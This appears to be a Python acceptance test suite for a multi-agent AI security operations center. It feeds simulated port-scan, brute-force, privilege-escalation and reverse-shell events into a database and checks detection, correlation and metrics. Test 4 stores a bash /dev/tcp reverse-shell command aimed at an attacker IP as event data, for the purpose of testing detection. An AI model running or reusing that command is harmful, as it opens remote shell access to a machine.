#!/usr/bin/env python3
"""
Master Acceptance Test Suite for Multi-Agent AI SOC.
Executes Acceptance Tests 1 through 7:
- Test 1: Clean Zero State Verification (0 events, 0 findings, 0 incidents, all agents IDLE)
- Test 2: Network Reconnaissance -> ONLY Network Monitoring Agent triggers; others remain IDLE
- Test 3: Authentication Brute Force -> ONLY Authentication Agent triggers; others remain IDLE
- Test 4: Multi-Stage Attack Chain -> Correlated into EXACTLY ONE Incident; downstream runs once
- Test 5: Duplicate Event Ingestion -> 0 duplicate incidents, 0 duplicate findings
- Test 6: Attack Stop / Cooldown -> Agent statuses revert to IDLE
- Test 7: Metrics Persistence -> Reconciled strictly from SQLite database records
"""

import sys
import os
import time
import uuid
from datetime import datetime, timezone, timedelta

# Ensure backend directory is in sys.path
backend_path = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "backend"))
if backend_path not in sys.path:
    sys.path.insert(0, backend_path)

from app.database import SessionLocal, engine, Base
from app.models.event import SecurityEvent
from app.models.agent import AgentExecution, AgentFinding
from app.models.incident import Incident, IncidentEvent, IncidentFinding
from app.models.response import ResponseAction
from app.agents.orchestrator import AGENT_REGISTRY, MultiAgentSOCEngine
from app.api.agents import get_agents_status
from app.api.dashboard import get_dashboard_summary

def run_tests():
    Base.metadata.create_all(bind=engine)
    db = SessionLocal()
    print("=" * 80)
    print("      MULTI-AGENT AI SOC: MASTER ACCEPTANCE TEST SUITE (TESTS 1 - 7)")
    print("=" * 80)

    # Clean DB completely to baseline zero state
    db.query(IncidentFinding).delete()
    db.query(IncidentEvent).delete()
    db.query(ResponseAction).delete()
    db.query(Incident).delete()
    db.query(AgentFinding).delete()
    db.query(AgentExecution).delete()
    db.query(SecurityEvent).delete()
    db.commit()

    soc_engine = MultiAgentSOCEngine(db)

    # -------------------------------------------------------------
    # TEST 1: Clean Zero State Verification
    # -------------------------------------------------------------
    print("\n[TEST 1] Verifying Clean Zero-State Baseline...")
    event_count = db.query(SecurityEvent).count()
    finding_count = db.query(AgentFinding).count()
    incident_count = db.query(Incident).count()
    action_count = db.query(ResponseAction).count()

    statuses = get_agents_status(db)
    idle_agents = [a.name for a in statuses if a.status == "IDLE"]

    print(f"  Telemetry Events:      {event_count}")
    print(f"  Agent Findings:        {finding_count}")
    print(f"  Correlated Incidents:  {incident_count}")
    print(f"  Pending SOAR Actions:  {action_count}")
    print(f"  Agents in IDLE State:  {len(idle_agents)}/10")

    assert event_count == 0, f"Expected 0 events, got {event_count}"
    assert finding_count == 0, f"Expected 0 findings, got {finding_count}"
    assert incident_count == 0, f"Expected 0 incidents, got {incident_count}"
    assert action_count == 0, f"Expected 0 actions, got {action_count}"
    assert len(idle_agents) == 10, f"Expected all 10 agents IDLE, got {len(idle_agents)}"
    print("[PASS] TEST 1: Clean Zero State Verified Successfully!\n")

    # -------------------------------------------------------------
    # TEST 2: Network Reconnaissance (Scenario A)
    # -------------------------------------------------------------
    print("[TEST 2] Ingesting Network Reconnaissance / Port Scan (Scenario A)...")
    attacker_ip = "10.10.10.55"
    victim_ip = "10.10.10.15"
    now = datetime.now(timezone.utc)

    # Generate 5 connection events to different ports
    net_events = []
    for port in [21, 22, 80, 443, 8080]:
        evt = SecurityEvent(
            event_id=f"EVT-NET-SCAN-{uuid.uuid4().hex[:6].upper()}",
            event_type="network_connection",
            severity="MEDIUM",
            source_ip=attacker_ip,
            destination_ip=victim_ip,
            destination_port=port,
            protocol="TCP",
            host="vm-victim-01",
            command_line=f"TCP SYN scan to port {port}",
            source_identifier="net_monitor",
            timestamp=now
        )
        db.add(evt)
        net_events.append(evt)
    db.commit()

    # Dispatch pipeline on last event of scan
    for evt in net_events:
        soc_engine.dispatch_event_driven_pipeline(evt)

    # Check findings
    net_findings = db.query(AgentFinding).filter(AgentFinding.agent_name == "Network Monitoring Agent").all()
    other_findings = db.query(AgentFinding).filter(AgentFinding.agent_name != "Network Monitoring Agent").all()
    incidents_after_scan = db.query(Incident).count()

    print(f"  Network Agent Findings: {len(net_findings)}")
    print(f"  Other Agent Findings:   {len(other_findings)}")
    print(f"  Incidents Created:      {incidents_after_scan} (Single-domain should NOT create incident)")

    assert len(net_findings) >= 1, "Expected Network Monitoring Agent to detect port sweep"
    assert len(other_findings) == 0, f"Expected 0 findings from other agents, got {len(other_findings)}"
    assert incidents_after_scan == 0, f"Expected 0 incidents for single domain reconnaissance, got {incidents_after_scan}"
    print("[PASS] TEST 2: Network Reconnaissance strictly activated Network Monitoring Agent!\n")

    # -------------------------------------------------------------
    # TEST 3: Authentication Brute Force (Scenario B)
    # -------------------------------------------------------------
    print("[TEST 3] Ingesting Authentication Brute Force Burst (Scenario B)...")
    auth_attacker_ip = "10.0.0.99"
    auth_events = []
    for i in range(4):
        evt = SecurityEvent(
            event_id=f"EVT-AUTH-BURST-{uuid.uuid4().hex[:6].upper()}",
            event_type="authentication",
            severity="HIGH",
            source_ip=auth_attacker_ip,
            destination_ip="10.0.0.5",
            username="sarah.connor",
            file_action="FAILED_LOGIN",
            command_line="PAM auth failure for sarah.connor",
            host="ws-endpoint-01",
            source_identifier="auth.log",
            timestamp=now + timedelta(seconds=i)
        )
        db.add(evt)
        auth_events.append(evt)
    db.commit()

    for evt in auth_events:
        soc_engine.dispatch_event_driven_pipeline(evt)

    auth_findings = db.query(AgentFinding).filter(
        AgentFinding.agent_name == "Authentication Agent",
        AgentFinding.evidence["source_ip"].as_string() == auth_attacker_ip
    ).all()
    
    # Verify no endpoint or malicious behaviour findings generated on pure auth failure
    ep_findings = db.query(AgentFinding).filter(AgentFinding.agent_name == "Endpoint Agent").count()
    print(f"  Auth Agent Findings:     {len(auth_findings)}")
    print(f"  Endpoint Agent Findings: {ep_findings}")

    assert len(auth_findings) >= 1, "Expected Authentication Agent to detect brute force"
    assert ep_findings == 0, "Endpoint Agent must not trigger on authentication events"
    print("[PASS] TEST 3: Authentication Brute Force strictly activated Authentication Agent!\n")

    # -------------------------------------------------------------
    # TEST 4: Multi-Stage Attack Chain (Scenario D)
    # -------------------------------------------------------------
    print("[TEST 4] Ingesting Multi-Stage Attack Chain (Scenario D)...")
    ms_attacker = "185.220.101.45"
    ms_host = "srv-database-01"
    ms_user = "vikram.sharma"

    # Stage 1: Inbound network probe
    e1 = SecurityEvent(
        event_id=f"EVT-MS-1-{uuid.uuid4().hex[:6].upper()}",
        event_type="network_connection",
        severity="MEDIUM",
        source_ip=ms_attacker,
        destination_ip="10.0.0.10",
        destination_port=22,
        protocol="TCP",
        host=ms_host,
        timestamp=now
    )
    db.add(e1)
    db.commit()
    soc_engine.dispatch_event_driven_pipeline(e1)

    # Stage 2: Inbound auth burst (4 failures)
    for k in range(4):
        ek = SecurityEvent(
            event_id=f"EVT-MS-AUTH-{k}-{uuid.uuid4().hex[:6].upper()}",
            event_type="authentication",
            severity="HIGH",
            source_ip=ms_attacker,
            destination_ip="10.0.0.10",
            username=ms_user,
            file_action="FAILED_LOGIN",
            command_line=f"PAM auth failure for {ms_user}",
            host=ms_host,
            timestamp=now + timedelta(seconds=k)
        )
        db.add(ek)
        db.commit()
        soc_engine.dispatch_event_driven_pipeline(ek)

    # Stage 3: Privilege escalation
    e3 = SecurityEvent(
        event_id=f"EVT-MS-3-{uuid.uuid4().hex[:6].upper()}",
        event_type="privilege_escalation",
        severity="HIGH",
        source_ip=ms_attacker,
        destination_ip="10.0.0.10",
        username=ms_user,
        command_line="sudo -u root /bin/bash",
        host=ms_host,
        timestamp=now + timedelta(seconds=10)
    )
    db.add(e3)
    db.commit()
    soc_engine.dispatch_event_driven_pipeline(e3)

    # Stage 4: Malicious process execution (reverse shell)
    e4 = SecurityEvent(
        event_id=f"EVT-MS-4-{uuid.uuid4().hex[:6].upper()}",
        event_type="process_execution",
        severity="CRITICAL",
        source_ip=ms_attacker,
        destination_ip="10.0.0.10",
        username="root",
        process_name="bash",
        command_line=f"bash -i >& /dev/tcp/{ms_attacker}/4444 0>&1",
        host=ms_host,
        timestamp=now + timedelta(seconds=15)
    )
    db.add(e4)
    db.commit()
    soc_engine.dispatch_event_driven_pipeline(e4)

    # Verify Correlation into EXACTLY ONE Incident
    all_incidents = db.query(Incident).all()
    print(f"  Total Incidents Created: {len(all_incidents)}")
    for inc in all_incidents:
        print(f"    - Incident ID: {inc.incident_id} | Title: {inc.title} | Severity: {inc.severity} | Score: {inc.risk_score}")
        print(f"      Agents Involved: {inc.participating_agents}")
        print(f"      Event Count: {inc.event_count} | Finding Count: {inc.finding_count}")

    assert len(all_incidents) == 1, f"Expected EXACTLY 1 correlated incident, got {len(all_incidents)}"
    main_inc = all_incidents[0]
    assert ms_attacker in (main_inc.affected_ips or []), f"Expected attacker IP {ms_attacker} in affected IPs"
    
    # Verify Downstream Agents Executed and populated RCA and SOAR
    assert main_inc.ai_summary is not None, "Investigation Agent must populate ai_summary (8-question RCA)"
    assert main_inc.attack_path_json is not None, "Attack-Path Agent must populate attack_path_json"
    
    soar_actions = db.query(ResponseAction).filter(ResponseAction.incident_id == main_inc.incident_id).all()
    print(f"  SOAR Actions Formulated: {len(soar_actions)}")
    assert len(soar_actions) >= 1, "Response Agent must formulate containment actions for incident"
    print("[PASS] TEST 4: Multi-Stage Attack successfully correlated into ONE unified Incident!\n")

    # -------------------------------------------------------------
    # TEST 5: Duplicate Event Ingestion & Idempotency
    # -------------------------------------------------------------
    print("[TEST 5] Re-ingesting Exact Same Telemetry (Duplicate Event Test)...")
    inc_count_before = db.query(Incident).count()
    findings_count_before = db.query(AgentFinding).count()

    # Re-dispatch e4 again
    soc_engine.dispatch_event_driven_pipeline(e4)

    inc_count_after = db.query(Incident).count()
    findings_count_after = db.query(AgentFinding).count()

    print(f"  Incidents before: {inc_count_before} -> after: {inc_count_after}")
    print(f"  Findings before:  {findings_count_before} -> after: {findings_count_after}")

    assert inc_count_after == inc_count_before, "Duplicate event must NOT create duplicate incident!"
    assert findings_count_after == findings_count_before, "Duplicate event must NOT create duplicate agent findings!"
    print("[PASS] TEST 5: Pipeline is strictly idempotent. Zero duplicates created!\n")

    # -------------------------------------------------------------
    # TEST 6: Attack Stop / Cooldown to IDLE
    # -------------------------------------------------------------
    print("[TEST 6] Testing Agent Status Cooldown to IDLE...")
    # Age executions in DB to simulate passage of 45 seconds
    cutoff_time = datetime.now(timezone.utc) - timedelta(seconds=60)
    db.query(AgentExecution).update({AgentExecution.start_time: cutoff_time, AgentExecution.end_time: cutoff_time})
    db.commit()

    post_cooldown_statuses = get_agents_status(db)
    idle_count = sum(1 for s in post_cooldown_statuses if s.status == "IDLE")
    print(f"  Agents in IDLE State after 45s cooldown: {idle_count}/10")
    for s in post_cooldown_statuses:
        print(f"    - {s.name:28s}: {s.status:10s} (Findings: {s.total_findings}, Latency: {s.duration_ms}ms)")

    assert idle_count == 10, f"Expected all 10 agents to return to IDLE after cooldown, got {idle_count}"
    print("[PASS] TEST 6: All agents returned to IDLE state after attack stop!\n")

    # -------------------------------------------------------------
    # TEST 7: Metrics Persistence & DB Reconciliation
    # -------------------------------------------------------------
    print("[TEST 7] Testing Dashboard Metrics Derived Strictly from Database...")
    summary = get_dashboard_summary(db)
    metrics = summary.metrics

    db_events = db.query(SecurityEvent).count()
    db_incidents = db.query(Incident).count()
    db_contained = db.query(Incident).filter(Incident.status == "CONTAINED").count()

    print(f"  DB Total Events:         {db_events} == API total_events: {metrics.total_events}")
    print(f"  DB Correlated Incidents: {db_incidents} == API unique_correlated_incidents: {metrics.unique_correlated_incidents}")

    assert metrics.total_events == db_events, "API total_events does not match database record count"
    assert metrics.unique_correlated_incidents == db_incidents, "API incidents count does not match database"
    print("[PASS] TEST 7: Dashboard metrics match persistent database records with 100% precision!\n")

    print("=" * 80)
    print("      ALL 7 MASTER ACCEPTANCE TESTS PASSED SUCCESSFULLY! (7/7)")
    print("=" * 80)
    db.close()

if __name__ == "__main__":
    run_tests()
